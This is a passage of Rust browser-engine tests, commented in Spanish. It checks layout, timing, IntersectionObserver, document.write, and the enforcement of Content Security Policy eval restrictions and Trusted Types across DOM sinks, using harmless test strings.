    let width = "var d = document.documentElement; [innerWidth - d.clientWidth, document.body.getBoundingClientRect().width - innerWidth].join(' ')";
    assert_eq!(t.js(width), "0 0");
    assert_eq!(
        t.js("d.style.scrollbarWidth = 'auto'; [innerWidth - d.clientWidth, document.body.getBoundingClientRect().width - innerWidth].join(' ')"),
        "15 -15"
    );
    assert_eq!(t.js("d.style.scrollbarWidth = 'thin'; String(innerWidth - d.clientWidth)"), "11");
    assert_eq!(t.js("d.style.scrollbarWidth = ''; String(innerWidth - d.clientWidth)"), "0");
}

#[test]
fn a_manual_clock_with_a_step_ends_a_script_that_waits_for_time_to_pass() {
    let mut t = Test::scripted();
    t.page.set_manual_clock_step(std::time::Duration::from_micros(20));
    t.load("<!DOCTYPE html><script>const t0 = performance.now(); while (performance.now() - t0 < 50) {} window.waited = performance.now() - t0;</script>");
    assert_eq!(t.js("waited >= 50 && waited < 60"), "true");
    // Lo que avanzo leyendo se queda, y un `tick` sigue sumando lo que dice.
    let before: f64 = t.js("const t1 = performance.now(); while (performance.now() - t1 < 50) {} String(performance.now())").parse().unwrap();
    t.tick(10);
    let after: f64 = t.js("performance.now()").parse().unwrap();
    assert!((9.5..12.0).contains(&(after - before)), "{before} {after}");
}

#[test]
fn commit_styles_writes_the_style_attribute_once() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body><script>let writes = 0;
      customElements.define('x-c', class extends HTMLElement { static observedAttributes = ['style']; attributeChangedCallback() { writes++; } });
      const e = document.createElement('x-c'); e.style.marginTop = '1px'; document.body.append(e);
      const a = e.animate({ opacity: [0.5, 0.5], visibility: ['hidden', 'hidden'] }, 1000);
      writes = 0; a.commitStyles();</script>",
    );
    assert_eq!(t.js("[writes, e.style.opacity, e.style.visibility, e.style.marginTop].join(' ')"), "1 0.5 hidden 1px");
}

/// Lo que la pagina pide en una sola tarea se hace todo, por mucho que sea: no hay colas que
/// descarten lo que no les quepa.
#[test]
fn nothing_asked_for_in_one_task_is_lost() {
    let mut t = Test::scripted();
    t.resource("https://example.test/tarde.js", "text/javascript", "document.title = 'corrio'");
    t.load("<!DOCTYPE html><p id=p>x</p>");
    // Mas entradas de historial de las que se anuncian una a una: la URL que se ve es la ultima.
    t.js("for (let i = 0; i < 100; i++) history.pushState(null, '', '/dir/' + i)");
    assert_eq!(t.host.same_document.last().map(String::as_str), Some("https://example.test/dir/99"));
    // Un script tras miles de elementos insertados.
    t.js("for (let i = 0; i < 5000; i++) document.body.append(document.createElement('i'));
          const s = document.createElement('script'); s.src = '/tarde.js'; document.body.append(s)");
    t.settle();
    assert_eq!(t.host.titles.last().map(String::as_str), Some("corrio"));
    // El valor de miles de campos puestos de golpe.
    t.js("for (let i = 0; i < 5000; i++) { const c = document.createElement('input'); c.id = 'c' + i; document.body.append(c); }");
    t.paint();
    t.js("for (let i = 0; i < 5000; i++) document.getElementById('c' + i).value = 'v' + i");
    assert_eq!(t.value("c4999"), "v4999");
    // Y miles de imagenes pedidas a la vez: la ultima tambien carga.
    t.resource("https://example.test/p.png", "image/png", png(1, 1, [0, 0, 0, 255]));
    t.js("for (let i = 0; i < 5000; i++) { const m = new Image(); if (i === 4999) m.onload = () => document.title = 'imagen'; m.src = '/p.png'; }");
    t.settle();
    assert_eq!(t.host.titles.last().map(String::as_str), Some("imagen"));
    // Miles de mensajes de WebSocket.
    t.js("var ws = new WebSocket('wss://example.test/s')");
    let Some(&WsCall::Open { socket, .. }) = t.host.sockets.last() else { panic!("{:?}", t.host.sockets) };
    t.page.ws_notice(&mut t.host, socket, WsNotice::Opened { protocol: String::new(), extensions: String::new() });
    t.js("for (let i = 0; i < 6000; i++) ws.send('m' + i)");
    let sent: Vec<&[u8]> = t.host.sockets.iter().filter_map(|c| if let WsCall::Send { data, .. } = c { Some(&data[..]) } else { None }).collect();
    assert_eq!((sent.len(), sent.last().copied()), (6000, Some(&b"m5999"[..])));
    // Y un worker que aun no empezo se queda con mas de lo que uno ocupado deja en cola.
    t.js("var w = new Worker(URL.createObjectURL(new Blob([`let n = 0; onmessage = e => { if (e.data === 'fin') postMessage(n); else n++; }`])));
          w.onmessage = e => document.title = 'worker ' + e.data;
          const big = 'x'.repeat(1 << 20); for (let i = 0; i < 40; i++) w.postMessage(big); w.postMessage('fin')");
    // El worker corre en su hilo: se espera a su respuesta, por lenta que sea la maquina.
    let end = std::time::Instant::now() + Duration::from_secs(60);
    while !t.host.titles.last().is_some_and(|x| x.starts_with("worker ")) && std::time::Instant::now() < end {
        t.serve();
        t.tick(1);
        std::thread::sleep(Duration::from_millis(2));
    }
    assert_eq!(t.host.titles.last().map(String::as_str), Some("worker 40"), "{:?}", t.errors());
}

/// La CSP juzga todos los atributos `style` que un script pone de golpe, tambien el ultimo.
#[test]
fn every_style_attribute_set_at_once_is_judged() {
    let mut t = Test::scripted();
    t.headers = vec![("Content-Security-Policy".into(), "style-src 'none'".into())];
    t.load("<!DOCTYPE html><body></body>");
    t.js("for (let i = 0; i < 5000; i++) { const d = document.createElement('div'); d.id = 's' + i; document.body.append(d); }");
    t.paint();
    t.js("var avisos = 0; document.addEventListener('securitypolicyviolation', () => avisos++);
          for (let i = 0; i < 5000; i++) document.getElementById('s' + i).setAttribute('style', 'width: 5px')");
    // Los avisos son tareas y cada vuelta corre las que caben en su tiempo: se sigue mientras
    // lleguen mas, por lenta que sea la maquina, y unas vueltas de sobra por si llegara alguno de mas.
    let all = |t: &mut Test| {
        let (mut last, mut quiet) = (String::new(), 0);
        while quiet < 8 {
            t.settle();
            let now = t.js("String(avisos)");
            quiet = if now == last { quiet + 1 } else { 0 };
            last = now;
        }
    };
    all(&mut t);
    t.js("document.title = [avisos, getComputedStyle(document.getElementById('s4999')).width === '5px'].join()");
    assert_eq!(t.host.titles.last().map(String::as_str), Some("5000,false"));
    // Lo mismo con el texto de miles de hojas `<style>` cambiado de golpe.
    t.js("for (let i = 0; i < 5000; i++) { const h = document.createElement('style'); h.textContent = 'a{}'; document.head.append(h); }");
    all(&mut t);
    t.js("avisos = 0; document.querySelectorAll('style').forEach((h, i) => h.firstChild.data = '#s' + i + ' { width: 5px }')");
    all(&mut t);
    // Las mismas para cada una, tambien para la ultima (ni una mas ni menos segun su numero).
    t.js("document.title = 'hojas ' + (avisos > 0 && avisos % 5000 === 0)");
    assert_eq!(t.host.titles.last().map(String::as_str), Some("hojas true"));
}

#[test]
fn the_document_timeline_keeps_its_time_until_the_next_frame() {
    let mut t = Test::scripted();
    t.page.set_manual_clock_step(std::time::Duration::from_micros(20));
    t.load("<!DOCTYPE html><p>x");
    t.js("window.r = []; const tl = document.timeline, a = tl.currentTime, t0 = performance.now();
      Promise.resolve().then(() => { while (performance.now() - t0 < 5) {} r.push(tl.currentTime === a);
        setTimeout(() => { r.push(tl.currentTime === a); setTimeout(() => r.push(tl.currentTime > a), 50); }, 0); }); 0");
    // De milisegundo en milisegundo: la tarea siguiente llega antes de que pase un fotograma.
    for _ in 0..80 {
        t.tick(1);
    }
    // En la microtarea y en la tarea siguiente, el mismo; pasado un fotograma, otro.
    assert_eq!(t.js("r.join(' ')"), "true true true");
}

#[test]
fn the_document_timeline_moves_with_a_frame_nobody_asked_it_during() {
    let mut t = Test::scripted();
    t.page.set_manual_clock_step(std::time::Duration::from_micros(20));
    t.load("<!DOCTYPE html><p>x");
    t.js("window.r = 'no'; const a = document.timeline.currentTime;
      new Promise(done => requestAnimationFrame(done)).then(() => { r = String(document.timeline.currentTime > a); }); 0");
    // El fotograma llega un poco antes de que pase lo que dura uno a 60 Hz.
    t.tick(16);
    assert_eq!(t.js("r"), "true");
}

#[test]
fn workers_busy_tells_whether_a_worker_still_has_work() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><script>window.w = new Worker(URL.createObjectURL(new Blob(['onmessage = () => { for (;;) {} }'], { type: 'text/javascript' })));</script>",
    );
    // Se espera el hecho, no un tiempo (regla 9).
    let wait = |t: &mut Test, busy: bool| {
        for _ in 0..20_000 {
            if t.page.workers_busy() == busy {
                return true;
            }
            t.tick(1);
            std::thread::sleep(std::time::Duration::from_millis(1));
        }
        false
    };
    assert!(wait(&mut t, false), "arrancado y sin nada que hacer");
    t.js("w.postMessage(1); 0");
    assert!(wait(&mut t, true), "ejecutando");
    t.tick(10);
    assert!(t.page.workers_busy());
    t.js("w.terminate(); 0");
    assert!(wait(&mut t, false), "terminado");
}

/// Con `root` explicita, su caja de borde o, si recorta, la de relleno sin barras, con los
/// porcentajes de `rootMargin` sobre ella; las cajas con desbordamiento intermedias recortan y
/// un absoluto escapa de las que no lo contienen. Lo mismo que Chrome.
#[test]
fn intersection_roots_and_clipping_follow_the_containing_blocks() {
    let mut t = Test::scripted();
    t.page.set_manual_clock(t.now);
    t.load(
        "<!DOCTYPE html><style>body{margin:0} div{height:50px} i{display:block;width:10px;height:10px}
         #plain,#scroller{width:300px;height:100px;border:10px solid;padding:20px} #scroller{overflow:scroll}</style>
         <div id=plain><i id=a></i></div><div id=scroller><div style='height:500px'></div><i id=b></i></div>
         <div style='overflow:hidden'><div style='height:200px'></div><i id=c></i></div>
         <div style='overflow:hidden'><i id=d style='position:absolute;margin-top:80px'></i></div>
         <div style='overflow:hidden;position:relative'><i id=e style='position:absolute;top:80px'></i></div>
         <div style='overflow:hidden'><div></div><i id=f></i></div><div id=other style='height:10px'></div><i id=g></i>",
    );
    t.js("function see(id, root, rootMargin) { new IntersectionObserver((l, o) => { const e = l[0], r = e.rootBounds;
           console.log([id, e.isIntersecting, r.x, r.y, r.width, r.height, e.intersectionRect.height].join(' ')); o.disconnect(); },
           { root: root && document.getElementById(root), rootMargin }).observe(document.getElementById(id)); }
         see('a', 'plain', '10%'); see('b', 'scroller'); see('b', 'scroller', '0px 0px 400% 0px'); see('c'); see('c', null, '1000px');
         see('d'); see('e'); see('f'); see('g', 'other');
         new IntersectionObserver(l => console.log('b ' + l[0].isIntersecting)).observe(document.getElementById('b')); 0");
    frames(&mut t);
    assert_eq!(
        t.logs(),
        [
            "a true -36 -16 432 192 10",
            "b false 10 170 325 125 0",
            "b true 10 170 325 625 10",
            "c false 0 0 800 600 0",
            "c false -1000 -1000 2800 2600 0",
            "d true 0 0 800 600 10",
            "e false 0 0 800 600 0",
            "f true 0 0 800 600 0",
            "g false 0 0 0 0 0",
            "b false",
        ]
    );
    // Al desplazar la caja, lo que escondia se ve: asi cargan las listas con desplazamiento propio.
    let before = t.logs().len();
    t.js("document.getElementById('scroller').scrollTop = 1000; 0");
    frames(&mut t);
    assert_eq!(t.logs()[before..], ["b true"]);
}

/// `scrollMargin` agranda cada contenedor con desplazamiento que hay entre el elemento y la raiz
/// (no uno que solo recorta).
#[test]
fn scroll_margin_grows_the_scroll_containers() {
    let mut t = Test::scripted();
    t.page.set_manual_clock(t.now);
    t.load(
        "<!DOCTYPE html><style>body{margin:0} .s{width:300px;height:100px;overflow:auto} .c{width:300px;height:100px;overflow:clip}
         .s div,.c div{height:150px} i{display:block;width:10px;height:10px}</style>
         <div class=s><div></div><i id=a></i></div><div class=c><div></div><i id=b></i></div>",
    );
    t.js("function see(id, scrollMargin) { new IntersectionObserver((l, o) => { console.log([id, o.scrollMargin, l[0].isIntersecting].join()); o.disconnect(); }, { scrollMargin }).observe(document.getElementById(id)); }
         see('a'); see('a', '40px'); see('a', '0px 0px 50px'); see('a', '100%'); see('b', '100%');
         try { new IntersectionObserver(() => {}, { scrollMargin: '1em' }) } catch (e) { console.log(e.name + ' ' + e.message) } 0");
    frames(&mut t);
    assert_eq!(
        t.logs(),
        [
            "SyntaxError Failed to construct 'IntersectionObserver': scrollMargin must be specified in pixels or percent.",
            "a,0px 0px 0px 0px,false",
            "a,40px 40px 40px 40px,false",
            "a,0px 0px 50px 0px,true",
            "a,100% 100% 100% 100%,true",
            "b,100% 100% 100% 100%,false",
        ]
    );
}

/// Una forma de un `<svg>` no tiene caja: la recortan su `<svg>` (si recorta) y las cajas de mas
/// arriba, y su `<svg>` puede ser la raiz. Con una raiz que no lo contiene, todo a cero.
#[test]
fn intersection_of_a_shape_inside_an_svg_is_clipped_by_its_boxes() {
    let mut t = Test::scripted();
    t.page.set_manual_clock(t.now);
    t.load(
        "<!DOCTYPE html><style>body{margin:0} svg{display:block;width:100px;height:100px}</style>
         <svg id=s><rect id=a x=10 y=10 width=20 height=20 /><rect id=b x=10 y=300 width=20 height=20 /></svg>
         <svg style='overflow:visible'><rect id=c x=10 y=300 width=20 height=20 /></svg>
         <div id=box style='height:50px;overflow:hidden'><svg><rect id=d x=10 y=80 width=20 height=20 /></svg></div>",
    );
    t.js("function see(id, root) { new IntersectionObserver((l, o) => { const e = l[0];
           console.log([id, e.isIntersecting, e.boundingClientRect.y, e.intersectionRect.height].join(' ')); o.disconnect(); },
           { root: root && document.getElementById(root) }).observe(document.getElementById(id)); }
         see('a'); see('b'); see('a', 's'); see('c'); see('d'); see('d', 'box'); see('a', 'box'); 0");
    frames(&mut t);
    assert_eq!(t.logs(), ["a true 10 20", "b false 300 0", "a true 10 20", "c true 400 20", "d false 280 0", "d false 280 0", "a false 0 0"]);
}

#[test]
fn lo_escrito_tras_document_open_se_carga_y_se_maqueta() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/hoja.css", "text/css", "#c { width: 123px; height: 30px }");
    // Grande: se compila en otro hilo.
    let js = format!("window.externo = document.getElementById('antes') !== null; // {}", "x".repeat(9000));
    t.resource("https://example.test/dir/w.js", "text/javascript", js);
    t.load("<!DOCTYPE html><title>uno</title><style>body { margin: 0 } div { height: 99px }</style><div id=viejo>viejo</div>");
    t.settle();
    t.js("document.open(); document.write('<!DOCTYPE html><title>dos</title><style>body { margin: 0 } #a { width: 70px; height: 40px }</style>');
          document.write('<link rel=stylesheet href=hoja.css><div id=a></div><div id=antes>');");
    // Lo escrito se maqueta sin cerrar, y lo que se anade despues al que sigue abierto tambien.
    assert_eq!(t.js("const a = document.getElementById('a'); a.offsetWidth + 'x' + a.offsetHeight"), "70x40");
    assert_eq!(t.js("const d = document.getElementById('antes'); const h = d.offsetHeight; document.write('texto'); String(h < d.offsetHeight)"), "true");
    t.js("document.write('</div><div id=c></div><script src=w.js></scr' + 'ipt><p id=p>fin</p>'); document.close()");
    t.settle();
    assert_eq!(t.js("const c = document.getElementById('c'); [c.offsetWidth, c.offsetHeight, window.externo, document.readyState, !!document.getElementById('p')].join()"), "123,30,true,complete,true");
    // Las hojas del documento anterior ya no cuentan.
    assert_eq!(t.js("const v = document.createElement('div'); document.body.appendChild(v); String(v.offsetHeight)"), "0");
    assert_eq!(t.host.titles.last().map(String::as_str), Some("dos"));
    assert!(t.errors().is_empty(), "{:?}", t.errors());
}

/// Sin 'unsafe-eval', ni `eval` ni `Function` y los suyos compilan cadenas, como en Chrome:
/// EvalError y aviso. Los manejadores en linea, los temporizadores ya admitidos y lo que no es
/// una cadena siguen igual.
#[test]
fn sin_unsafe_eval_no_se_compilan_cadenas() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><meta http-equiv=Content-Security-Policy content=\"default-src 'unsafe-inline'\"><script>
         window.seen = [];
         document.addEventListener('securitypolicyviolation', e => seen.push([e.effectiveDirective, e.blockedURI, e.disposition, e.sample].join(' ')));
         const F = function () {}, A = async function () {}, G = function* () {}, AG = async function* () {};
         const tries = {
           direct: () => eval('window.ran = 1'),
           indirect: () => (0, eval)('window.ran = 1'),
           method: () => window.eval('window.ran = 1'),
           plain: () => Function('window.ran = 1')(),
           built: () => new Function('a', 'return a'),
           ctor: () => F.constructor('window.ran = 1')(),
           async: () => A.constructor('window.ran = 1')(),
           generator: () => G.constructor('window.ran = 1')(),
           asyncGenerator: () => AG.constructor('window.ran = 1')(),
         };
         window.out = [];
         for (const k in tries) try { tries[k](); out.push(k + ' ran'); } catch (e) { out.push(k + ' ' + e.name); }
         try { eval('1'); } catch (e) { window.message = e.message; }
         window.same = eval(7) + ' ' + (eval(window) === window);
         </script><button id=b onclick=\"window.clicked = typeof eval\">x</button>",
    );
    assert_eq!(
        t.js("out.join()"),
        "direct EvalError,indirect EvalError,method EvalError,plain EvalError,built EvalError,ctor EvalError,async EvalError,generator EvalError,asyncGenerator EvalError"
    );
    assert_eq!(t.js("String(window.ran) + ' ' + same"), "undefined 7 true");
    assert_eq!(
        t.js("message"),
        "Evaluating a string as JavaScript violates the following Content Security Policy directive because 'unsafe-eval' is not an allowed source of script: default-src 'unsafe-inline'\".\n"
    );
    assert_eq!(t.js("document.getElementById('b').click(); clicked"), "function");
    t.wait_until(|t| t.js("seen.length >= 10") == "true");
    assert_eq!(t.js("seen.length + ' ' + seen[0] + '|'"), "10 script-src eval enforce |");
}

/// Con varias politicas basta que una lo niegue; la de solo aviso avisa (con muestra si la pide) y
/// deja pasar; con 'unsafe-eval' no hay ni aviso. Los temporizadores con cadena, igual.
#[test]
fn las_politicas_de_eval_se_suman_y_la_de_aviso_no_bloquea() {
    let script = "<!DOCTYPE html><script>window.seen = [];
         document.addEventListener('securitypolicyviolation', e => seen.push(e.disposition + ' [' + e.sample + ']'));
         setTimeout('window.timer = 1', 0);
         try { window.out = eval(\"'ran' /* 0123456789012345678901234567890123456789 */\") + Function('a', 'return a')(1); } catch (e) { window.out = e.name; }</script>";
    for (headers, out, timer, seen) in [
        (vec![("Content-Security-Policy", "script-src 'unsafe-inline' 'unsafe-eval'")], "ran1", "1", ""),
        (
            vec![("Content-Security-Policy", "script-src 'unsafe-inline' 'unsafe-eval'"), ("Content-Security-Policy", "script-src 'unsafe-inline'")],
            "EvalError",
            "undefined",
            "enforce [],enforce []",
        ),
        (
            vec![("Content-Security-Policy-Report-Only", "script-src 'unsafe-inline' 'report-sample'")],
            "ran1",
            "1",
            "report [window.timer = 1],report ['ran' /* 0123456789012345678901234567890],report [(function anonymous(a\n) {\nreturn a\n})]",
        ),
    ] {
        let mut t = Test::scripted();
        t.headers = headers.iter().map(|(n, v)| (n.to_string(), v.to_string())).collect();
        t.load(script);
        t.tick(10).settle();
        assert_eq!(t.js("out + '|' + window.timer + '|' + seen.join()"), format!("{out}|{timer}|{seen}"), "{headers:?}");
    }
}

/// Compilar WebAssembly pide 'wasm-unsafe-eval' (que no deja `eval`) o 'unsafe-eval'.
#[test]
fn compilar_wasm_pide_permiso_de_eval() {
    let script = "<!DOCTYPE html><script>const bytes = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0]);
         const response = () => new Response(bytes, { headers: { 'content-type': 'application/wasm' } });
         const name = p => p.then(() => 'ran', e => e.name);
         let sync = 'ran'; try { new WebAssembly.Module(bytes); } catch (e) { sync = e.name; }
         let text = 'ran'; try { eval('1'); } catch (e) { text = e.name; }
         Promise.all([sync, text, name(WebAssembly.compile(bytes)), name(WebAssembly.instantiate(bytes)), name(WebAssembly.compileStreaming(response())), name(WebAssembly.instantiateStreaming(response()))])
           .then(r => window.out = r.join());</script>";
    for (policy, out) in [
        ("script-src 'unsafe-inline'", "CompileError,EvalError,CompileError,CompileError,CompileError,CompileError"),
        ("script-src 'unsafe-inline' 'wasm-unsafe-eval'", "ran,EvalError,ran,ran,ran,ran"),
    ] {
        let mut t = Test::scripted();
        t.headers = vec![("Content-Security-Policy".into(), policy.into())];
        t.load(script);
        t.settle();
        assert_eq!(t.js("out"), out, "{policy}");
    }
}

/// Con `require-trusted-types-for 'script'`, cada sumidero rechaza una cadena y admite el valor de
/// su politica; lo que no es un sumidero sigue admitiendo cadenas.
#[test]
fn con_trusted_types_los_sumideros_rechazan_cadenas() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><meta http-equiv=Content-Security-Policy content=\"require-trusted-types-for 'script'\">
         <div id=ed contenteditable>x</div><script>
         const p = trustedTypes.createPolicy('p', { createHTML: s => s, createScript: s => s, createScriptURL: s => s });
         const H = s => p.createHTML(s), S = s => p.createScript(s), U = s => p.createScriptURL(s);
         const make = (name, ns) => ns ? document.createElementNS('http://www.w3.org/2000/svg', name) : document.createElement(name);
         const div = () => document.body.appendChild(make('div'));
         const doc = () => document.implementation.createHTMLDocument('');
         const shadow = () => div().attachShadow({ mode: 'open' });
         const owned = () => { const s = make('script'); s.setAttribute('src', U('a.js')); return s.getAttributeNode('src'); };
         const html = {
           innerHTML: v => div().innerHTML = v,
           shadowInnerHTML: v => shadow().innerHTML = v,
           outerHTML: v => div().outerHTML = v,
           insertAdjacentHTML: v => div().insertAdjacentHTML('beforeend', v),
           write: v => doc().write(v),
           writeln: v => doc().writeln(v),
           setHTMLUnsafe: v => div().setHTMLUnsafe(v),
           shadowSetHTMLUnsafe: v => shadow().setHTMLUnsafe(v),
           parseHTMLUnsafe: v => Document.parseHTMLUnsafe(v),
           parseFromString: v => new DOMParser().parseFromString(v, 'text/html'),
           createContextualFragment: v => document.createRange().createContextualFragment(v),
           srcdoc: v => make('iframe').srcdoc = v,
           srcdocAttribute: v => make('iframe').setAttribute('SrcDoc', v),
         };
         const url = {
           src: v => make('script').src = v,
           setAttribute: v => make('script').setAttribute('src', v),
           setAttributeNS: v => make('script').setAttributeNS(null, 'src', v),
           svgBaseVal: v => make('script', true).href.baseVal = v,
           svgXlink: v => make('script', true).setAttributeNS('http://www.w3.org/1999/xlink', 'xlink:href', v),
           worker: v => new Worker(v),
         };
         const script = {
           onclick: v => make('div').setAttribute('onclick', v),
           text: v => make('script').text = v,
           textContent: v => make('script').textContent = v,
           innerText: v => make('script').innerText = v,
           timeout: v => setTimeout(v, 0),
           interval: v => clearInterval(setInterval(v, 0)),
         };
         window.accepted = []; window.refused = []; window.other = [];
         const tries = (sinks, trust, plain) => {
           for (const k in sinks) {
             try { sinks[k](plain); accepted.push(k); } catch (e) { if (e.name !== 'TypeError') other.push(k + ' ' + e.name); }
             try { sinks[k](trust(plain)); } catch (e) { refused.push(k + ' ' + e.message); }
           }
         };
         tries(html, H, '<i>x</i>');
         tries(url, U, 'a.js');
         // Los de `Attr` son DOMString: hasta el valor de confianza pasa a cadena y se rechaza.
         for (const [k, f] of Object.entries({
           attrValue: v => owned().value = v, attrNodeValue: v => owned().nodeValue = v, attrTextContent: v => owned().textContent = v,
         })) for (const v of ['a.js', U('a.js')])
           try { f(v); accepted.push(k); } catch (e) { if (e.name !== 'TypeError') other.push(k + ' ' + e.name); }
         tries(script, S, '1');
         for (const [k, f] of Object.entries({
           setAttributeNode: v => { const a = document.createAttribute('src'); a.value = v; make('script').setAttributeNode(a); },
           setNamedItem: v => { const a = document.createAttribute('onclick'); a.value = v; make('div').attributes.setNamedItem(a); },
         })) try { f('1'); accepted.push(k); } catch (e) { if (e.name !== 'TypeError') other.push(k + ' ' + e.name); }
         const d = div();
         try { d.innerHTML = '<b>no</b>'; } catch (e) { window.message = e.message; }
         window.left = d.innerHTML;
         d.setAttribute('one', '1'); d.setAttribute('onfoo', 'window.custom = 1'); d.dispatchEvent(new Event('foo'));
         try { document.createElementNS('http://www.w3.org/1998/Math/MathML', 'mrow').setAttribute('onclick', '1'); window.math = 'ran'; } catch (e) { window.math = e.name; }
         try { document.implementation.createHTMLDocument('').execCommand('insertHTML', false, 'x'); window.otherExec = 'ran'; } catch (e) { window.otherExec = e.name; }
         try { document.createElement('script').setAttributeNS(null, 'SRC', 'x'); window.upper = 'ran'; } catch (e) { window.upper = e.name; }
         d.setAttribute('title', 't'); d.textContent = 't'; d.toggleAttribute('onfocus'); make('iframe').src = 'a.html'; make('a').href = 'a.html';
         window.code = [() => eval('1'), () => (0, eval)('1'), () => Function('return 1'), () => new Function(S('a'), 'return a'), () => new Function('a', S('return a'))]
           .map(f => { try { f(); return 'ran'; } catch (e) { return e.name; } }).join();
         try { eval('1'); } catch (e) { window.evalMessage = e.message; }
         window.trustedCode = eval(S('6 * 7')) + ' ' + new Function(S('a'), S('return a'))(5);
         const ed = document.getElementById('ed');
         getSelection().selectAllChildren(ed);
         try { document.execCommand('insertHTML', false, '<b>no</b>'); window.exec = 'ran'; } catch (e) { window.exec = e.name; }
         window.execTrusted = document.execCommand('insertHTML', false, H('<b>si</b>')) + ' ' + ed.innerHTML;
         </script>",
    );
    t.settle();
    assert_eq!(t.js("accepted.join() + '|' + refused.join() + '|' + other.join()"), "||");
    assert_eq!(t.js("message"), "Failed to set the 'innerHTML' property on 'Element': This document requires 'TrustedHTML' assignment.");
    assert_eq!(t.js("left"), "");
    // Lo que no es un manejador conocido admite cadenas, pero no se ejecuta.
    assert_eq!(t.js("String(window.custom) + ' ' + math + ' ' + otherExec + ' ' + upper"), "undefined TypeError TypeError ran");
    assert_eq!(t.js("code"), "EvalError,EvalError,EvalError,EvalError,EvalError");
    assert_eq!(t.js("evalMessage"), "Evaluating a string as JavaScript violates this document's Trusted Type assignment requirements.");
    assert_eq!(t.js("trustedCode"), "42 5");
    assert_eq!(t.js("exec + '|' + execTrusted"), "TypeError|true <b>si</b>");
}

/// La politica `default` recibe cada cadena suelta con su tipo y su sumidero, y manda lo que
/// devuelve; `null` es un `TypeError` y lo que lanza sale tal cual. Con `eval` no puede cambiarla.
#[test]
fn la_politica_default_de_trusted_types() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><meta http-equiv=Content-Security-Policy content=\"require-trusted-types-for 'script'\"><div id=d></div><script>
         window.seen = [];
         const make = type => (s, t, sink) => {
           seen.push(t + ' ' + sink);
           if (sink === 'Function') window.fn = s;
           if (s === 'window.typed = 1') document.getElementById('typed').removeAttribute('type');
           if (s === 'null') return null;
           if (s === 'boom') throw new RangeError('boom');
           return s.replace('antes', 'despues');
         };
         trustedTypes.createPolicy('default', { createHTML: make(), createScript: make(), createScriptURL: make() });
         const d = document.getElementById('d');
         d.innerHTML = '<b>antes</b>'; window.html = d.innerHTML;
         try { d.innerHTML = 'null'; } catch (e) { window.failed = e.name + ' ' + e.message; }
         try { d.innerHTML = 'boom'; } catch (e) { window.thrown = e.name; }
         d.innerHTML = null; window.empty = d.childNodes.length;
         const s = document.createElement('script'); s.src = 'antes.js'; window.src = s.getAttribute('src');
         window.code = eval('1 + 1') + ' ' + Function('return 7')();
         try { eval('\"antes\"'); } catch (e) { window.changed = e.name; }
         setTimeout('window.timer = \"antes\"', 0);
         // `value` es DOMString: un valor de confianza pasa a cadena y vuelve a pasar por la politica.
         d.setAttribute('title', ''); d.setAttribute('onclick', 'x()');
         const own = trustedTypes.createPolicy('own', { createScript: s => s });
         d.getAttributeNode('onclick').value = own.createScript('antes()'); window.attr = d.getAttribute('onclick');
         // La politica ve el script antes de que se mire su tipo.
         const m = document.createElement('script'); m.id = 'typed'; m.type = 'text/x-data';
         m.appendChild(document.createTextNode('window.typed = 1'));
         document.head.appendChild(m);
         </script>",
    );
    t.tick(10).settle();
    assert_eq!(t.js("html + '|' + thrown + '|' + empty + '|' + src"), "<b>despues</b>|RangeError|0|despues.js");
    assert_eq!(
        t.js("failed"),
        "TypeError Failed to set the 'innerHTML' property on 'Element': This document requires 'TrustedHTML' assignment and the 'default' policy failed to execute."
    );
    assert_eq!(t.js("code + ' ' + changed + ' ' + timer"), "2 7 EvalError despues");
    assert_eq!(t.js("fn + '|' + attr + '|' + typed"), "function anonymous(\n) {\nreturn 7\n}|despues()|1");
    assert_eq!(
        t.js("[...new Set(seen)].join()"),
        "TrustedHTML Element innerHTML,TrustedScriptURL HTMLScriptElement src,TrustedScript eval,TrustedScript Function,TrustedScript Window setTimeout,TrustedScript Element onclick,TrustedScript HTMLScriptElement text"
    );
}

/// Cada cadena suelta avisa con `trusted-types-sink` y la muestra de Chrome (el sumidero y 40
/// unidades); la politica de solo aviso la deja pasar.
#[test]
fn trusted_types_avisa_y_la_politica_de_solo_aviso_no_bloquea() {
    let script = "<!DOCTYPE html><div id=d></div><script>window.seen = [];
         document.addEventListener('securitypolicyviolation', e => seen.push([e.effectiveDirective, e.blockedURI, e.disposition, e.sample].join(' ')));
         const d = document.getElementById('d');
         const out = [];
         for (const f of [() => d.innerHTML = '0123456789012345678901234567890123456789XYZ', () => d.setAttribute('onclick', 'x()'), () => Function('return 1')(), () => eval('2')])
           try { f(); out.push('ran'); } catch (e) { out.push(e.name); }
         window.out = out.join();</script>";
    for (header, out, how) in [
        ("Content-Security-Policy", "TypeError,TypeError,EvalError,EvalError", "enforce"),
        ("Content-Security-Policy-Report-Only", "ran,ran,ran,ran", "report"),
    ] {
        let mut t = Test::scripted();
        t.headers = vec![(header.into(), "require-trusted-types-for 'script'".into())];
        t.load(script);
        t.settle();
        assert_eq!(t.js("out"), out, "{header}");
        let want = ["Element innerHTML|0123456789012345678901234567890123456789", "Element onclick|x()", "Function|(\n) {\nreturn 1\n}", "eval|2"]
            .map(|sample| format!("require-trusted-types-for trusted-types-sink {how} {sample}"));
        assert_eq!(t.js("seen.join()"), want.join(","), "{header}");
    }
}

/// El codigo de un `<script>` solo corre si llego por el analizador o por sus sumideros; si no,
/// pasa por la politica `default` al prepararlo.
#[test]
fn un_script_solo_corre_con_texto_de_confianza() {
    let script = "<!DOCTYPE html><meta http-equiv=Content-Security-Policy content=\"require-trusted-types-for 'script'\"><script type=text/x-later id=later>window.ran++</script><body><svg><script type=text/x-later>window.ran++</script></svg><script>
         const p = trustedTypes.createPolicy('p', { createScript: s => s });
         const code = p.createScript('window.ran++');
         const node = s => s.appendChild(document.createTextNode('window.ran++'));
         const cases = {
           text: s => { s.text = code; },
           textContent: s => { s.textContent = code; },
           innerText: s => { s.innerText = code; },
           clone: s => { s.text = code; return s.cloneNode(true); },
           textNode: s => { node(s); },
           nodeTextContent: s => { Object.getOwnPropertyDescriptor(Node.prototype, 'textContent').set.call(s, 'window.ran++'); },
           appended: s => { s.text = code; node(s); },
           parsed: () => { const s = document.getElementById('later'); s.type = ''; return s; },
